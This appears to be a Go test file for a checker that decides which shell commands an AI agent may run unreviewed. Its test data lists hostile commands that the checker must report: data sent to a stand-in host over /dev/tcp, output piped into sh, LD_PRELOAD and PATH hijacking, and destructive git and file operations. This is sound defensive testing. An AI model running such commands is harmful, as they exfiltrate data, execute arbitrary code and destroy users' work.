package safety

import (
	"encoding/json"
	"testing"
)

// wrapped is a command as an agent can also write it: in a nested shell and
// after a harmless step.
func wrapped(cmd string) []string {
	quoted, _ := json.Marshal(cmd)
	forms := []string{cmd, "echo ok && " + cmd, cmd + "; true"}
	if string(quoted) == `"`+cmd+`"` {
		forms = append(forms, `bash -c "`+cmd+`"`, "sh <<'EOF'\n"+cmd+"\nEOF\n")
	}
	return forms
}

// Only a call that is recognised with its options and operands can count as
// harmless. Everything else has to be reported.
func TestHeldCallThatIsNotRecognisedIsReported(t *testing.T) {
	for _, cmd := range []string{
		// Redirects of a program that changes nothing itself.
		"touch d > notes.txt", "mkdir -p d > notes.txt", "true > notes.txt",
		// Git calls that lose uncommitted or unnamed work, or write elsewhere.
		"git checkout path/a.txt", "git checkout notes.txt", "git reset HEAD~2", "git reset --soft HEAD~1", "git reset --keep HEAD~1",
		"git merge --abort", "git rebase --abort", "git cherry-pick --abort", "git merge feature", "git commit --amend -m x",
		"git fetch origin +main:main", "git fetch --force origin main:main", "git fetch origin main:main", "git fetch https://x.example/r.git",
		"git fetch --prune", "git remote set-url origin x", "git remote remove origin", "git config user.name x", "git archive -o a.txt HEAD",
		"git submodule update --force", "git switch -C main", "git switch --discard-changes main", "git switch --detach", "git branch -f main x",
		"git branch --edit-descr", "git branch --unset-up", "git tag -f v1", "git tag -d v1", "git stash clear", "git stash pop", "git clean -f",
		"git diff --outpu=notes.txt", "git log --ext-diff -p", "git grep --open-files x", "git --git-dir=/x status", "git -c core.pager=x log",
		"git add -p", "git mv -f a b", "git rm a.txt", "git notes add", "git update-index --assume-unchanged a", "git bundle create x HEAD",
		"git worktree add ../w",
		// Options that run a program or write another file.
		"tar cf a.tar --checkpoint=1 --checkpoint-action=exec=x .", "sort --compress-program=x a", "sort --compress-pr x a", "sort -o notes.txt a",
		"install -s --strip-program=x a b", "sed -i.bak s/a/b/ notes.txt", "sed -f x a", "sed --file=x a", "sed s/a/b/e a", "find . -fls notes.txt",
		"find . -exec sh {} +", "find . -files0-from x", "rg --pre x y", "rg -z x", "file -C -m x", "rsync -a --delete b/ c/", "awk -f x a",
		"awk '{ print > 1 }' a", "gawk 'BEGIN { getline x < \"/inet/tcp/0/h/80\" }'", "cp -b a b", "cp --backup=simple a b", "ln -sf a b",
		// Assignments that change what runs, where it connects or what loads.
		"PATH=/x ls", "LD_PRELOAD=/x ls", "DYLD_INSERT_LIBRARIES=/x ls", "PYTHONPATH=/x python3 -c 'print(1)'", "NODE_OPTIONS=x ls",
		"GIT_EXTERNAL_DIFF=x git diff", "GIT_PAGER=x git log", "https_proxy=http://x ls", "env PATH=/x ls", "env -i ls", "PATH=/x; ls",
		"export PATH=/x; ls", "export $(cat x); ls", "declare -x PATH=/x; ls", "PATH+=:/x; ls", "PATH=/x", "for f in a b; do ls $f; done",
		"BASH_ENV=x bash -c ls", "alias ls=x; ls", "unset PATH; ls", "read PATH < x; ls",
		// Network use beyond a plain download.
		"curl -Q 'DELE a' ftp://x.example/", "curl telnet://x.example", "curl ftp://x.example/a", "curl 'https://x.example/?k=1'", "curl https://a:b@x.example/",
		"curl -H 'X: 1' https://x.example/", "curl -K x https://x.example/", "curl -x http://p https://x.example/", "curl x.example", "curl $URL",
		"wget --execute x https://x.example/", "wget --post-fi=x https://x.example/", "cat < /dev/tcp/x.example/80", "cat a > /dev/tcp/x.example/80", "cat < $X",
		"fetch https://x.example/", "curl -fsSL https://x.example/a.json", "wget -q https://x.example/deploy",
		// The repository of another folder has its own settings and hooks, and
		// a switch overwrites an ignored file.
		"git -C sub status", "git switch main", "git checkout -b new main", "git switch -c new main",
		// Programs that sed and awk can hide in more than one way.
		"awk 'BEGIN{system\\\n(\"x\")}'", "awk 'BEGIN{ \"x\" | getline }'", "awk 'BEGIN{ getline x < (\"/in\" \"et/tcp/0/h/80\") }'", "awk '{ print | \"sh\" }' a",
		"sed -n 's/[/]/#/w notes.txt' a", "sed 'a\\\nfoo\\\\\nw notes.txt' a", "sed -i p 'w notes.txt' a", "sed -i s/a/b/ a", "sed -ni p a", "sed -e p -e 'w x' a",
		"sed 's/a/b/;w x' a", "sed 's/a/b/w x' a", "sed '1!w x' a", "sed 'p\nw x' a", "sed s/a/\\/w x/ a",
		"sed 'w x' -e p a", "sed -n 1p -e 'w x' a", "sed s/a/b/ a", "sed -i '' s/a/b/ a", "awk '{ print $1 }' a", "python3 -c 'print(1)'", "python3 - <<'EOF'\nprint(1)\nEOF\n",
		"python3 -c 'import json'", "python3 -c '__import__(\"x\")'",
		"chmod 777 a", "chmod 4755 a", "chmod 0666 a", "chmod g+w a", "chmod u+s a", "chmod a=rwx a", "chmod +t a", "chmod -R o+rwx .",
		// Moves that keep nothing.
		"mv a.txt /dev/null", "mv -t /dev a.txt", "mv --backup=simple a b", "mv a b > /dev/null; mv c /dev/null",
		"chmod 600 /dev/sda", "xargs rm < a", "ls | xargs rm", "/tmp/cat a", "./ls", "nohup ls", "tee >(sh) < a", "echo x > >(sh)",
		"sudo ls", "trap x EXIT", "source x", "printf -v PATH x", "PROMPT_COMMAND=x ls",
	} {
		for _, form := range wrapped(cmd) {
			if _, bad, local := heldShell(form); !bad && local.Loss == "" && len(local.Changes) == 0 {
				t.Errorf("%q counts as harmless", form)
			}
		}
	}
	// A change of a file is judged by its saved copy, but these forms have
	// effects beyond the file that they name.
	for _, cmd := range []string{"mv a.txt /dev/null", "sed -i.bak s/a/b/ notes.txt", "cp -b a b", "git mv -f a b", "mv a b; mv c /dev/null", "PATH=/x touch a > b"} {
		if _, bad, local := heldShell(cmd); !bad && local.Loss == "" {
			t.Errorf("%q: only changes %+v", cmd, local.Changes)
		}
	}
}

// Ordinary work stays recognised, so that the agent can still decide.
func TestHeldOrdinaryCallIsHarmless(t *testing.T) {
	for _, cmd := range []string{
		"ls -la", "ls | head -5", "cat a.txt | grep -n x | sort -u | uniq -c", "grep -rn TODO .", "grep -rn \"$X\" src", "rg -n x src", "find . -name '*.go' -type f",
		"wc -l a.txt", "head -n 5 a.txt", "jq .a b.json", "diff a b", "sed -n 1,20p a.txt", "echo done", "pwd", "cd sub && ls",
		"test -f a.txt && echo yes", "file a.txt", "mkdir -p a/b", "touch a", "time ls", "timeout 5 ls", "LC_ALL=C sort a", "NO_COLOR=1 ls", "command -v go",
		"bash -c 'ls'", "sh <<'EOF'\nls\nEOF\n", "ls 2>/dev/null", "ls 2>&1",
		"git status", "git status --short", "git diff --stat", "git log --oneline -5", "git show HEAD", "git --no-pager log", "git branch", "git branch -a",
		"git branch --show-current", "git branch --merged main", "git branch new", "git remote -v", "git remote get-url origin", "git rev-parse HEAD",
		"git add -A", "git add a.txt", "git commit -am 'x y'", "git commit -m x a.txt", "git stash push -m x", "git stash list", "git switch -c new", "git checkout -b new",
		"git restore --staged a.txt", "git reset", "git reset -q HEAD a.txt", "git clean -nd", "git fetch", "git fetch origin main", "git tag",
		"git tag v1", "git config --get user.name", "git config --list", "git worktree list", "git ls-files", "git blame a.txt", "git grep -n x", "git rm --cached a.txt",
	} {
		if reason, bad, local := heldShell(cmd); bad || local.Loss != "" || len(local.Changes) != 0 {
			t.Errorf("%q: %s %+v", cmd, reason, local)
		}
	}
}

// A statement that seems to only read can call a function, and a client can
// send it to any server.
func TestHeldDatabaseCallIsReported(t *testing.T) {
	for _, cmd := range []string{`psql -c "select 1"`, `psql -h db.example -c "select 'x'"`, `mysql -e 'select 1'`, `sqlite3 app.db "select 1"`, `sqlcmd -Q "select 1"`, "redis-cli get x"} {
		if _, bad, _ := heldShell(cmd); !bad {
			t.Errorf("%q counts as a read", cmd)
		}
	}
	if _, bad, _ := IrreversibilityHeld("mcp__db__run", json.RawMessage(`{"query":"select 1"}`), "/work", "/home/u"); !bad {
		t.Error("a tool of a server counts as a read")
	}
}
